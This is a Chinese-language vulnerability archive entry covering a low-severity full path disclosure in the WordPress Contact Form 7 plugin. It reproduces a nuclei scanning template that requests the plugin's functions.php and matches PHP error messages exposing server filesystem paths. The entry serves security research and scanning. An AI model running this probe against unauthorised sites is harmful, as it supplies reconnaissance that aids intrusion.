---
title: 'wp-contact-form-7-fpd: WordPress Contact Form 7 - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: WordPress Contact Form 7
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-contact-form-7-fpd.yaml
biupoc_url: https://poc.biu.life/ti/d1rcnB0dxEj_2DbR4L5ZrW46jOCXVnbbDr1AIxVkg6dpSZWmHmnVkvCon1Iu4StapWk_dzC0LXInFyHCZU084aZnyXmP3I-MbQkurFfDHGyA9EUPgdgTEw
references:
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-contact-form-7-full-path-disclosure_28548
- https://s4e.io/tools/wordpress-contact-form-7-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-contact-form-7-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20414124529
- https://cve.imfht.com/poc_detail/173332fd27005ad71a436f376ca4f4195c1381de
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
---

# wp-contact-form-7-fpd: WordPress Contact Form 7 - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/d1rcnB0dxEj_2DbR4L5ZrW46jOCXVnbbDr1AIxVkg6dpSZWmHmnVkvCon1Iu4StapWk_dzC0LXInFyHCZU084aZnyXmP3I-MbQkurFfDHGyA9EUPgdgTEw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：WordPress Contact Form 7
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

The WordPress Contact Form 7 plugin was detected to be vulnerable to Full Path Disclosure, where direct access to PHP files revealed the full server filesystem path and could aid further exploitation.

## PoC

```yaml
id: wp-contact-form-7-fpd

info:
  name: WordPress Contact Form 7 - Full Path Disclosure
  author: pussycat0x
  severity: low
  description: |
    The WordPress Contact Form 7 plugin was detected to be vulnerable to Full Path Disclosure, where direct access to PHP files revealed the full server filesystem path and could aid further exploitation.
  reference:
    - https://wordpress.org/plugins/contact-form-7/
  tags: wordpress,wp-plugin,fpd,contact-form-7,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/contact-form-7/includes/functions.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 500'
          - 'contains(body, "wp-content/plugins/contact-form-7")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:") || contains_all(body, "Warning:", "failed to open stream")'
        condition: and
# digest: 4a0a0047304502201019a19ed93c898e2e95ac01be2737d77888376f206a5039cd9536e5c4ebb408022100c00e7a23c98b0672751ef9039cce21938ebed85b44b20c3e6bfd7714b931b66c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-contact-form-7-fpd-wordpress-contact-form-7-full-path-disclosure.yaml`](../../pocs/2026/2026_wp-contact-form-7-fpd-wordpress-contact-form-7-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-contact-form-7-fpd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/wordpress-contact-form-7-full-path-disclosure_28548
- https://s4e.io/tools/wordpress-contact-form-7-full-path-disclosure-scanner
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-contact-form-7-fpd.yaml
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/20414124529
- https://cve.imfht.com/poc_detail/173332fd27005ad71a436f376ca4f4195c1381de
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.6
